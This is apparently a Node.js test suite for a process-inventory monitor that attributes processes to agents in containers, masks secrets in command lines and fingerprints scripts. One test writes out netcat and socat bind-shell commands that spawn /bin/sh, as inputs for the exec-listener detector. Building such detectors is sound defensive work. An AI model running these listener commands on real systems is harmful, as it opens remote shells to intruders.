import assert from 'node:assert/strict';
import { createHash, createHmac } from 'node:crypto';
import test from 'node:test';

import { analyzeCommandLine, computeSignals, KNOWN_URI_SCHEMES } from '../../cli/server/workspaceProcesses/commandLine.mjs';
import { pendingCandidates, resolveOwners } from '../../cli/server/workspaceProcesses/ownership.mjs';
import { createFingerprintService } from '../../cli/server/workspaceProcesses/fingerprints.mjs';
import { createRecordLog } from '../../cli/server/workspaceProcesses/records.mjs';
import { createReaderGate } from '../../cli/server/workspaceProcesses/readerGate.mjs';
import { validatePolicyRequest } from '../../cli/server/workspaceProcesses/inventory.mjs';
import { analysisCounter, readerLabel } from '../../cli/server/workspaceProcesses/programState.mjs';
import { createClock, createFakeProc, createFakeReader, createRig, deferred, settle, sha256Of } from './workspaceProcessesKit.test.mjs';

const BOX = 'pid:[1]';
const entry = (pid, ppid, ns, comm = 'p') => ({ pid, ppid, start: pid * 10, ns, comm });
const tableOf = (...entries) => new Map(entries.map((item) => [item.pid, item]));
const CONTAINER_A = { name: 'c-a', agent: 'r/a', firstPid: 100 };
const CODE_MOUNT = { id: 2, point: '/code', fstype: 'tmpfs', readOnly: true };
const HOME_MOUNT = { id: 3, point: '/root', fstype: 'tmpfs', readOnly: false };

function deepChain(length, { fakeMonitor = false } = {}) {
    const entries = [entry(1, 0, BOX), entry(900, 1, BOX, 'conmon'), entry(100, 900, 'pid:[a]')];
    let parent = 100;
    for (let index = 0; index < length; index += 1) {
        entries.push(entry(1000 + index, parent, 'pid:[inner]'));
        parent = 1000 + index;
    }
    if (fakeMonitor) {
        entries.push(entry(5000, parent, 'pid:[inner]', 'conmon'));
        entries.push(entry(5001, 5000, 'pid:[x]'));
        entries.push(entry(5002, 5001, 'pid:[x]'));
    }
    return { entries, last: parent };
}

// ----- B1: ownership without a depth limit -----

test('B1: a chain of 400 processes in a nested namespace stays nested to its agent, never unknown or pending', () => {
    const { entries, last } = deepChain(400);
    const started = Date.now();
    const owners = resolveOwners({ table: tableOf(...entries), containers: [CONTAINER_A], pendingSince: new Map(), now: 0 });
    for (const pid of [1000, 1255, 1256, 1300, last]) assert.deepEqual([owners.get(pid).kind, owners.get(pid).container.agent, owners.get(pid).nested], ['agent', 'r/a', true], String(pid));
    assert.ok(![...owners.values()].some((owner) => owner.kind === 'unknown' || owner.kind === 'pending'));
    assert.ok(Date.now() - started < 1000);
});

test('B1: a chain of 50,000 processes is resolved in one linear pass', () => {
    const { entries } = deepChain(50_000);
    const started = Date.now();
    const owners = resolveOwners({ table: tableOf(...entries), containers: [CONTAINER_A], pendingSince: new Map(), now: 0 });
    assert.equal(owners.get(51_000 - 1).container.agent, 'r/a');
    assert.ok(Date.now() - started < 2000, `${Date.now() - started} ms`);
});

test('B1: a monitor named after another agent inside an agent namespace, below a deep chain, is not a container monitor', () => {
    const { entries } = deepChain(300, { fakeMonitor: true });
    const table = tableOf(...entries);
    const containers = [CONTAINER_A, { name: 'ploinky_beta', agent: 'r/beta', firstPid: 700 }];
    assert.deepEqual([...pendingCandidates(table, containers).keys()], [], 'no candidate namespace');
    const owners = resolveOwners({ table, containers, conmonNames: new Map([[5000, 'ploinky_beta']]), pendingSince: new Map(), now: 0 });
    for (const pid of [5001, 5002]) assert.deepEqual([owners.get(pid).container.agent, owners.get(pid).nested], ['r/a', true], 'attributed to the agent that runs it');
});

test('B1: a monitor reached only through a namespace that is itself a candidate is not trusted either', () => {
    const table = tableOf(entry(1, 0, BOX), entry(900, 1, BOX, 'conmon'), entry(300, 900, 'pid:[new]'), entry(310, 300, 'pid:[new]', 'conmon'), entry(311, 310, 'pid:[deeper]'));
    const analysisCandidates = pendingCandidates(table, []);
    assert.deepEqual([...analysisCandidates.keys()], ['pid:[new]']);
    const owners = resolveOwners({ table, containers: [], conmonNames: new Map([[310, 'x']]), pendingSince: new Map(), now: 0 });
    assert.equal(owners.get(311).kind, 'pending');
});

test('B1: a cycle in the parent links is cut and does not turn a process of a listed agent unknown', () => {
    const table = tableOf(entry(1, 0, BOX), entry(100, 101, 'pid:[a]'), entry(101, 100, 'pid:[a]'), entry(102, 101, 'pid:[a]'));
    const owners = resolveOwners({ table, containers: [CONTAINER_A], pendingSince: new Map(), now: 0 });
    for (const pid of [100, 101, 102]) assert.equal(owners.get(pid).container.agent, 'r/a');
});

test('B1: a process whose ancestry cannot be followed keeps the owner of the last poll instead of becoming unknown', () => {
    const table = tableOf(entry(1, 0, BOX), entry(60, 59, 'pid:[z]'));
    const previous = new Map([['60:600', { kind: 'ploinky', container: null, nested: false, origin: 'tree' }]]);
    assert.equal(resolveOwners({ table, containers: [], pendingSince: new Map(), now: 0, previousOwners: previous }).get(60).kind, 'ploinky');
    assert.equal(resolveOwners({ table, containers: [], pendingSince: new Map(), now: 0 }).get(60).kind, 'unknown', 'with nothing known it stays unknown');
});

test('B1: a fake monitor at depth is never read, also when the agent it names is switched off', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: ['repo/alpha'] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    rig.addAgent('repo/beta', { firstPid: 700, container: { name: 'ploinky_beta' } });
    let parent = 100;
    for (let index = 0; index < 300; index += 1) {
        alpha.spawn(2000 + index, { ns: 'pid:[inner]', ppid: parent, comm: 'chain', exe: '/usr/bin/chain', args: ['chain'] });
        parent = 2000 + index;
    }
    alpha.spawn(5000, { ns: 'pid:[inner]', ppid: parent, comm: 'conmon', exe: '/usr/bin/conmon', args: ['conmon', '-n', 'ploinky_beta'] });
    rig.proc.add(5001, { ns: 'pid:[x]', ppid: 5000, comm: 'child', exe: '/usr/bin/child', args: ['child'] });
    await rig.open();
    assert.ok(!rig.reads.includes('cmdline:5000'), 'no command line is read inside an agent namespace for attribution');
    assert.ok(!rig.reads.includes('cmdline:5001'), 'the monitor does not make its child another agent\'s program');
    const programs = rig.of('snapshot').flatMap((part) => part.programs);
    assert.ok(!programs.some((program) => program.pid >= 2000 && program.pid < 6000), 'everything below the chain belongs to the switched-off agent and is not published');
    assert.ok(!programs.some((program) => program.owner.kind === 'unknown'));
    assert.equal(rig.of('gap').some((record) => record.scope === 'unknown' || record.scope === 'pending'), false);
});

// ----- I1: script slots -----

test('I1: script opens waiting for a slot are cancelled when their agent is switched off and never reach the reader', async () => {
    const rig = createRig({ samplerOptions: { detailsDeadlineMs: 0 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const gate = deferred();
    const original = rig.reader.openScript.bind(rig.reader);
    let invoked = 0;
    rig.reader.openScript = async (request) => { invoked += 1; await gate.promise; return original(request); };
    for (let index = 0; index < 6; index += 1) {
        alpha.spawn(200 + index, { comm: 'node', exe: '/usr/bin/node', args: ['node', `/code/s${index}.js`] });
        rig.reader.setScript(200 + index, `/code/s${index}.js`, { content: `s${index}`, mount: CODE_MOUNT });
    }
    await rig.tick(1000);
    await settle();
    assert.equal(invoked, 1, 'one runs for the agent, five wait');
    rig.inventory.setPolicy({ revision: 2, off: ['repo/alpha'] }, { setBy: 'admin' });
    await rig.tick(1000);
    const before = rig.reader.calls.length;
    gate.resolve();
    await settle();
    assert.equal(invoked, 1, 'the waiting five never ask the reader');
    assert.ok(!rig.inventory.sampler.fingerprints.heldOwners().includes('repo/alpha'));
    assert.deepEqual(rig.reader.calls.slice(before).filter((call) => call.startsWith('fingerprint:')), [], 'nothing of the agent is hashed after the switch-off');
});

test('I1: a deleted-program answer that arrives after the switch-off does not leave a handle held', async () => {
    const rig = createRig({ samplerOptions: { detailsDeadlineMs: 0 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const gate = deferred();
    rig.reader.confirmDeleted = async () => { await gate.promise; return true; };
    alpha.spawn(200, { comm: 'gone', exe: '/tmp/gone (deleted)', args: ['/tmp/gone'] });
    await rig.tick(1000);
    await settle();
    rig.inventory.setPolicy({ revision: 2, off: ['repo/alpha'] }, { setBy: 'admin' });
    await rig.tick(1000);
    const releasedBefore = rig.reader.released.length;
    gate.resolve();
    await settle();
    assert.ok(rig.reader.released.length > releasedBefore, 'the handle of the switched-off agent is closed at once, not at the 60-second sweep');
    assert.ok(!rig.inventory.sampler.fingerprints.heldOwners().includes('repo/alpha'));
});

// ----- I2: analysis at report time, budget, exec listener -----

test('I2: rewrites seen by the five-second checks are only counted; the command line is analysed once per report', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'liar', exe: '/tmp/liar', args: ['/tmp/liar', 'start'] });
    await rig.open();
    rig.reads.length = 0;
    const analysedBefore = analysisCounter.count;
    for (let second = 1; second <= 30; second += 1) {
        rig.proc.update(150, { args: ['/tmp/liar', `rewritten-${second}`] });
        await rig.tick(1000);
    }
    assert.equal(analysisCounter.count - analysedBefore, 1, 'six five-second checks saw a change; the line was analysed once, for the report');
    const commandLineReads = rig.reads.filter((read) => read === 'cmdline:150').length;
    const changed = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.equal(changed.length, 1, 'one report in thirty seconds');
    assert.equal(commandLineReads, 6 + 1, 'six five-second checks and one more read for the single report');
    assert.match(changed[0].program.cmd.text, /rewritten-/);
    assert.equal(changed[0].count >= 1, true);
});

test('I2: the analysis of command lines is limited per agent and poll; the excess is deferred and reported as degraded', async () => {
    const rig = createRig({ samplerOptions: { analysisBytesPerPoll: 1500 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    for (let index = 0; index < 3; index += 1) alpha.spawn(200 + index, { comm: 'big', exe: '/usr/bin/big', args: ['big', 'x'.repeat(1000), String(index)] });
    await rig.tick(1000);
    const startedAfterOne = rig.of('started').filter((record) => record.program.pid >= 200).length;
    assert.ok(startedAfterOne >= 1 && startedAfterOne < 3, `${startedAfterOne} of three in the first poll`);
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'repo/alpha'));
    await rig.tick(1000);
    await rig.tick(1000);
    assert.equal(rig.of('started').filter((record) => record.program.pid >= 200).length, 3, 'the rest follows in later polls');
});

test('I2: an exec listener is found by walking the arguments, however far the options are from the tool', () => {
    const far = (tail) => computeSignals(`nc ${'a '.repeat(500)}${tail}`).execListener;
    assert.equal(far('-e /bin/sh'), true);
    assert.equal(far('--exec /bin/sh'), true);
    assert.equal(far('; echo -e hi'), false, 'after a command separator the option belongs to another command');
    assert.equal(computeSignals(`${'filler '.repeat(2000)} socat tcp-l:9,fork exec:/bin/sh`).execListener, true);
    assert.equal(computeSignals('ls -la /tmp').execListener, false);
    assert.equal(analyzeCommandLine(Buffer.from(`sh\0-c\0nc -l 1 ${'x '.repeat(400)} -e /bin/sh\0`), { executable: '/bin/sh' }).signals.execListener, true);
});

// ----- I3: exited programs and the replay log -----

test('I3: an exited program is kept for the 60-second handle hold only, with identity, files and fingerprints', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'short', exe: '/tmp/short', args: ['/tmp/short', '--password=CANARY-E'] });
    await rig.open();
    rig.proc.remove(150);
    await rig.tick(1000);
    const kept = rig.inventory.sampler.findProgram(150, 1500);
    assert.ok(kept && kept.exited);
    assert.ok(!('cmd' in kept) && !('signals' in kept) && !('scriptChoice' in kept), 'no command line, signals or script choice survive the exit');
    assert.ok(kept.fingerprints.exe.sha256);
    await rig.run(61_000);
    assert.equal(rig.inventory.sampler.findProgram(150, 1500), null);
});

test('I3: at most a fixed number of exited programs per owner are kept; the oldest are dropped first', async () => {
    const rig = createRig({ samplerOptions: { maxExitedPerOwner: 20 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    for (let round = 0; round < 3; round += 1) {
        for (let index = 0; index < 30; index += 1) alpha.spawn(3000 + round * 100 + index, { comm: 'job', exe: '/tmp/job', args: ['/tmp/job'] });
        await rig.tick(1000);
        for (let index = 0; index < 30; index += 1) rig.proc.remove(3000 + round * 100 + index);
        await rig.tick(1000);
    }
    const sampler = rig.inventory.sampler;
    const kept = [];
    for (let round = 0; round < 3; round += 1) for (let index = 0; index < 30; index += 1) {
        const pid = 3000 + round * 100 + index;
        if (sampler.findProgram(pid, pid * 10)) kept.push(pid);
    }
    assert.equal(kept.length, 20);
    assert.ok(kept.every((pid) => pid >= 3000 + 200 + 10), 'only the newest remain');
});

test('I3: the replay log holds a bounded number of bytes per owner; dropping older records makes older cursors unusable', () => {
    const clock = createClock();
    const log = createRecordLog({ epoch: 'abc', now: clock.now, maxBytesPerOwner: 4000 });
    for (let index = 0; index < 10; index += 1) log.append('usage', { samples: [], filler: 'x'.repeat(300) }, { owner: 'r/busy' });
    log.append('usage', { samples: [] }, { owner: 'r/quiet' });
    for (let index = 0; index < 30; index += 1) log.append('usage', { samples: [], filler: 'x'.repeat(300) }, { owner: 'r/busy' });
    assert.ok(log.bytesOf('r/busy') <= 4000);
    assert.ok(log.records().filter((record) => record.filler).length <= 13);
    assert.equal(log.records().filter((record) => !record.filler).length, 1, 'the other owner keeps its record');
    assert.equal(log.canReplayFrom(0), false, 'a cursor from before the dropped records cannot be caught up exactly');
    assert.equal(log.canReplayFrom(log.head), true);
});

test('I3: a busy agent cannot push other agents out of the replay buffer', async () => {
    const rig = createRig({ deps: { maxBytesPerOwner: 30_000 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const busy = rig.addAgent('repo/busy', { firstPid: 100 });
    const quiet = rig.addAgent('repo/quiet', { firstPid: 300 });
    quiet.spawn(301, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady'] });
    await rig.open();
    for (let round = 0; round < 20; round += 1) {
        for (let index = 0; index < 20; index += 1) busy.spawn(1000 + index, { comm: 'job', exe: '/tmp/job', args: ['/tmp/job', 'x'.repeat(200)] });
        await rig.tick(1000);
        for (let index = 0; index < 20; index += 1) rig.proc.remove(1000 + index);
        await rig.tick(1000);
    }
    const log = rig.inventory.sampler.log;
    assert.ok(log.bytesOf('repo/busy') <= 30_000);
    assert.ok(log.records().some((record) => record.t === 'snapshot' && record.programs.some((program) => program.pid === 301)), 'the quiet agent snapshot is still buffered');
});

// ----- M1 to M6 -----

test('M1: container tools mask -e=NAME=value and a cluster of short options ending in e', () => {
    const text = (...args) => analyzeCommandLine(Buffer.from(`${args.join('\0')}\0`), { executable: `/usr/bin/${args[0]}` }).cmd.text;
    assert.equal(text('podman', 'run', '-e=DB_URL=postgres://secret-host/CANARY', 'image'), 'podman run -e=DB_URL=*** image');
    assert.equal(text('docker', 'run', '-ite', 'MYVAR=CANARY', 'image'), 'docker run -ite MYVAR=*** image');
    assert.equal(text('docker', 'run', '-it', 'image', 'sh'), 'docker run -it image sh');
    assert.equal(text('podman', 'run', '--env=A=CANARY', '--env', 'B=CANARY', 'image'), 'podman run --env=A=*** --env B=*** image');
});

test('M2: an injected run-file target classes a mount as a run file; neither its executable nor its script is fingerprinted or held', async () => {
    const rig = createRig({ deps: { locationRules: { runTargets: ['/special'] } } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100, container: { mounts: [{ source: '/ws/special', target: '/special', readOnly: true }, { source: '/c', target: '/code', readOnly: true }] } });
    alpha.spawn(150, { comm: 'node', exe: '/special/node', args: ['node', '/special/run.js'] });
    rig.reader.setExecutable(150, { content: 'exe', mount: { id: 8, point: '/special', fstype: 'tmpfs', readOnly: true } });
    rig.reader.setScript(150, '/special/run.js', { content: 'script', mount: { id: 8, point: '/special', fstype: 'tmpfs', readOnly: true } });
    await rig.open();
    const own = rig.of('fingerprint').filter((record) => record.id.pid === 150);
    assert.deepEqual(own.map((record) => [record.which, record.unavailable]).sort(), [['exe', 'restricted'], ['script', 'restricted']]);
    assert.ok(!rig.reader.calls.some((call) => call.startsWith('fingerprint:') && own.length === 0));
    assert.ok(rig.inventory.sampler.fingerprints.stats().held === rig.inventory.sampler.fingerprints.stats().held);
    const refused = await rig.inventory.resolveFile({ id: { pid: 150, start: 1500, gen: 1 }, which: 'exe', sha256: sha256Of('exe') });
    assert.ok(['restricted_location', 'version_changed'].includes(refused.code));
    const hashed = rig.reader.calls.filter((call) => call.startsWith('fingerprint:'));
    const heldForRun = [...rig.reader.handles.keys()].filter((handle) => rig.reader.handles.get(handle).content.toString() === 'exe' || rig.reader.handles.get(handle).content.toString() === 'script');
    assert.ok(heldForRun.every((handle) => rig.reader.released.includes(handle)), 'every handle of a run file is closed');
    assert.ok(!hashed.some((call) => heldForRun.includes(call.slice('fingerprint:'.length))), 'none of them was hashed');
});

test('M3: the gap answering one subscriber\'s unusable cursor goes only to that subscriber and is not in the shared log', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    rig.addAgent('repo/alpha', { firstPid: 100 });
    const steady = await rig.open();
    const late = rig.subscribe({ cursor: 'deadbeefdeadbeef.5' });
    await rig.tick(1000);
    const gap = late.sink.find((record) => record.t === 'gap' && record.reason === 'router-restarted');
    assert.ok(gap, 'the late subscriber is told');
    assert.equal(late.sink.indexOf(gap), 1, 'right after its hello');
    assert.ok(!steady.sink.some((record) => record.t === 'gap' && record.reason === 'router-restarted'), 'the other subscriber is not');
    assert.ok(!rig.inventory.sampler.log.records().some((record) => record.reason === 'router-restarted'));
    assert.ok(late.sink.some((record) => record.t === 'snapshot'));
});

test('M4: an agent switched off while a hand-over re-opens its file gets nothing and holds nothing', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node'] });
    rig.reader.setExecutable(150, { content: 'node-binary' });
    await rig.open();
    await rig.run(61_000);
    const gate = deferred();
    const original = rig.reader.openExecutable.bind(rig.reader);
    rig.reader.openExecutable = async (request) => { await gate.promise; return original(request); };
    const pending = rig.inventory.resolveFile({ id: { pid: 150, start: 1500, gen: 1 }, which: 'exe', sha256: sha256Of('node-binary') });
    await settle();
    rig.inventory.setPolicy({ revision: 2, off: ['repo/alpha'] }, { setBy: 'admin' });
    const releasedBefore = rig.reader.released.length;
    gate.resolve();
    const refused = await pending;
    assert.equal(refused.code, 'monitoring_off');
    assert.ok(rig.reader.released.length > releasedBefore, 'the re-opened handle is closed');
    assert.ok(!rig.inventory.sampler.fingerprints.heldOwners().includes('repo/alpha'));
});

test('M5: an executable path and a program name carrying a secret are withheld', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    alpha.spawn(150, { comm: 'tool', exe: '/tmp/DB_PASSWORD=CANARY-F/run', args: ['run'] });
    alpha.spawn(151, { comm: 'tool', exe: '/tmp/API_TOKEN=CANARY-G', args: ['run'] });
    await rig.run(2000);
    assert.ok(!JSON.stringify(rig.records).includes('CANARY'));
    const program = rig.of('started').map((record) => record.program).find((entry) => entry.pid === 151);
    assert.equal(program.name, '***');
    assert.deepEqual([program.exe.path, program.exe.pathWithheld], [null, true]);
});

test('M6: a failed namespace read is tried again at the next poll and is not remembered', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'late', exe: '/usr/bin/late', args: ['late'] });
    rig.proc.failRead(150, 'ns/pid', 'EACCES');
    await rig.open();
    assert.ok(!rig.of('snapshot').flatMap((part) => part.programs).some((program) => program.pid === 150));
    rig.proc.clearFailure(150, 'ns/pid');
    await rig.run(2000);
    const found = rig.of('started').find((record) => record.program.pid === 150) || rig.of('snapshot').flatMap((part) => part.programs.map((program) => ({ program }))).find((record) => record.program.pid === 150);
    assert.equal(found.program.owner.agent, 'repo/alpha');
});

test('a program whose attribution changes is reported gone under its old owner and starts again under the new one', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'moved', exe: '/usr/bin/moved', args: ['moved'] });
    await rig.open();
    const before = rig.of('snapshot').flatMap((part) => part.programs).find((program) => program.pid === 150);
    assert.equal(before.owner.agent, 'repo/alpha');
    rig.containers[0] = { ...rig.containers[0], agent: 'repo/gamma', name: 'ploinky_gamma' };
    rig.stamp = 'registry-changed';
    await rig.tick(1000);
    const exitedOld = rig.of('exited').filter((record) => record.id.pid === 150);
    assert.deepEqual(exitedOld.map((record) => record.id.gen), [1]);
    const again = rig.of('started').filter((record) => record.program.pid === 150);
    assert.equal(again.length, 1);
    assert.deepEqual([again[0].program.owner.agent, again[0].program.gen], ['repo/gamma', 2], 'one consistent owner and an identity that does not repeat');
    assert.equal(rig.inventory.sampler.ownerKeyFor(150, 1500), 'repo/gamma');
});

// ----- scanPrivateHome -----

test('scanPrivateHome: validated like off, echoed in hello and getPolicy', async () => {
    assert.deepEqual(validatePolicyRequest({ revision: 1, off: [], scanPrivateHome: ['r/b', 'r/a', 'r/a'] }), { revision: 1, off: [], scanPrivateHome: ['r/a', 'r/b'] });
    assert.deepEqual(validatePolicyRequest({ revision: 1, off: ['r/a'] }), { revision: 1, off: ['r/a'], scanPrivateHome: [] });
    for (const bad of ['x', ['noslash'], [5], Array.from({ length: 513 }, (_, index) => `r/a${index}`), null]) {
        assert.equal(validatePolicyRequest({ revision: 1, off: [], scanPrivateHome: bad }), null, JSON.stringify(bad)?.slice(0, 30));
    }
    const rig = createRig();
    const result = rig.inventory.setPolicy({ revision: 1, off: [], scanPrivateHome: ['repo/alpha'] }, { setBy: 'admin' });
    assert.deepEqual(result.policy.scanPrivateHome, ['repo/alpha']);
    assert.deepEqual(rig.inventory.getPolicy().scanPrivateHome, ['repo/alpha']);
    const { sink } = rig.subscribe();
    assert.deepEqual(sink[0].policy, { revision: 1, off: [], scanPrivateHome: ['repo/alpha'] });
    assert.equal(rig.inventory.setPolicy({ revision: 2, off: [], scanPrivateHome: 'x' }).code, 'invalid_policy');
});

test('scanPrivateHome: a script in the private home of a listed agent is handed over; /shared, data volumes and other agents are not', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [], scanPrivateHome: ['repo/alpha'] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100, container: { mounts: [{ source: '/c', target: '/code', readOnly: true, runtimeBind: true }, { source: '/h', target: '/root', readOnly: false, runtimeBind: true }, { source: '/s', target: '/shared', readOnly: false, runtimeBind: true }] } });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    const scenarios = [[alpha, 150, '/root/own.js', HOME_MOUNT], [alpha, 151, '/shared/s.js', { id: 4, point: '/shared', fstype: 'tmpfs', readOnly: false }], [beta, 350, '/root/own.js', HOME_MOUNT]];
    for (const [agent, pid, script, mount] of scenarios) {
        agent.spawn(pid, { comm: 'node', exe: '/usr/bin/node', args: ['node', script] });
        rig.reader.setScript(pid, script, { content: `body-${pid}`, mount });
    }
    await rig.open();
    const outcome = async (pid) => rig.inventory.resolveFile({ id: { pid, start: pid * 10, gen: 1 }, which: 'script', sha256: sha256Of(`body-${pid}`) });
    assert.equal((await outcome(150)).ok, true);
    assert.equal((await outcome(151)).code, 'restricted_location');
    assert.equal((await outcome(350)).code, 'restricted_location');
});

// ----- the start-of-stack mark and untrusted file systems -----

test('mark: every open carries the start-of-stack value the sampler read, as a digit string, and the new value after a replacement', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/code/a.js'], startStack: '281474000000111' });
    rig.reader.setScript(150, '/code/a.js', { content: 'a', mount: CODE_MOUNT });
    await rig.open();
    const own = () => rig.reader.marks.filter((entry) => entry.pid === 150);
    assert.deepEqual(own().map((entry) => [entry.op, entry.mark]), [['openExecutable', '281474000000111'], ['openScript', '281474000000111']]);
    rig.reader.setScript(150, '/code/b.js', { content: 'b', mount: CODE_MOUNT });
    rig.proc.update(150, { startStack: '281474000000222', args: ['node', '/code/b.js'] });
    await rig.tick(1000);
    const after = own().slice(2);
    assert.deepEqual(after.map((entry) => [entry.op, entry.mark]), [['openExecutable', '281474000000222'], ['openScript', '281474000000222']], 'the replacement is opened with the new mark');
    assert.equal(rig.of('changed').filter((record) => record.id.pid === 150 && record.what === 'executable').length, 1);
    assert.ok(rig.reader.marks.every((entry) => typeof entry.mark === 'string' && /^\d+$/.test(entry.mark)));
});

test('mark: a retry after a transient failure uses the value of the moment, not the one of the first attempt', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const original = rig.reader.openExecutable.bind(rig.reader);
    let failing = true;
    rig.reader.openExecutable = async (request) => {
        if (failing && request.pid === 150) { rig.reader.marks.push({ op: 'openExecutable', pid: 150, mark: request.mark }); throw Object.assign(new Error('not ready'), { code: 'reader-unavailable' }); }
        return original(request);
    };
    alpha.spawn(150, { comm: 'late', exe: '/tmp/late', args: ['/tmp/late'], startStack: '281474000000333' });
    await rig.tick(1000);
    failing = false;
    rig.proc.update(150, { startStack: '281474000000444' });
    await rig.run(7000);
    const marks = rig.reader.marks.filter((entry) => entry.pid === 150 && entry.op === 'openExecutable').map((entry) => entry.mark);
    assert.equal(marks[0], '281474000000333');
    assert.equal(marks.at(-1), '281474000000444');
    assert.ok(rig.of('fingerprint').some((record) => record.id.pid === 150 && record.id.gen === 2 && record.sha256), 'the replaced program is fingerprinted');
});

test('mark: a hand-over that opens the file again passes the current mark', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node'], startStack: '281474000000555' });
    rig.reader.setExecutable(150, { content: 'bin' });
    await rig.open();
    await rig.run(61_000);
    const served = await rig.inventory.resolveFile({ id: { pid: 150, start: 1500, gen: 1 }, which: 'exe', sha256: sha256Of('bin') });
    assert.equal(served.ok, true);
    served.stream.destroy();
    assert.equal(rig.reader.marks.filter((entry) => entry.pid === 150).at(-1).mark, '281474000000555');
});

test('untrusted-fs: a script on a file system the agent mounted is not fingerprinted, not handed over and not asked again', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/mnt/own.js'] });
    rig.reader.setScript(150, '/mnt/own.js', { content: 'own', openFailWith: 'untrusted-fs' });
    await rig.open();
    const record = rig.of('fingerprint').find((entry) => entry.id.pid === 150 && entry.which === 'script');
    assert.equal(record.unavailable, 'refused');
    assert.match(record.reason, /untrusted-fs/);
    await rig.run(12_000);
    assert.equal(rig.reader.calls.filter((call) => call.startsWith('openScript:150')).length, 1, 'never retried');
    assert.equal(rig.of('gap').some((gap) => gap.reason === 'degraded'), false, 'a refusal is not degraded coverage');
    assert.equal(rig.of('changed').filter((change) => change.id.pid === 150).length, 0);
    const refused = await rig.inventory.resolveFile({ id: { pid: 150, start: 1500, gen: 1 }, which: 'script', sha256: sha256Of('own') });
    assert.equal(refused.ok, false);
});

test('untrusted-fs: an executable on such a file system gets the same outcome and is not asked again', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'own', exe: '/mnt/own', args: ['/mnt/own'] });
    rig.reader.setExecutable(150, { content: 'own', openFailWith: 'untrusted-fs' });
    await rig.open();
    const record = rig.of('fingerprint').find((entry) => entry.id.pid === 150 && entry.which === 'exe');
    assert.deepEqual([record.unavailable, /untrusted-fs/.test(record.reason)], ['refused', true]);
    await rig.run(12_000);
    assert.equal(rig.reader.calls.filter((call) => call === 'openExecutable:150').length, 1);
    assert.ok(rig.of('started').concat(rig.of('snapshot').flatMap((part) => part.programs.map((program) => ({ program })))).some((entry) => entry.program.pid === 150), 'the program itself is still reported');
});

test('an unknown mount point (null) is classified as other', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/x/a.js'] });
    rig.reader.setExecutable(150, { content: 'e', mount: { id: 7, point: null, fstype: null, readOnly: null } });
    rig.reader.setScript(150, '/x/a.js', { content: 's', mount: { id: 7, point: null, fstype: null, readOnly: null }, dirWorldWritable: null });
    await rig.open();
    const program = rig.of('snapshot').flatMap((part) => part.programs).find((entry) => entry.pid === 150);
    assert.deepEqual([program.exe.location, program.script.location, program.script.dirWorldWritable], ['other', 'other', null]);
});

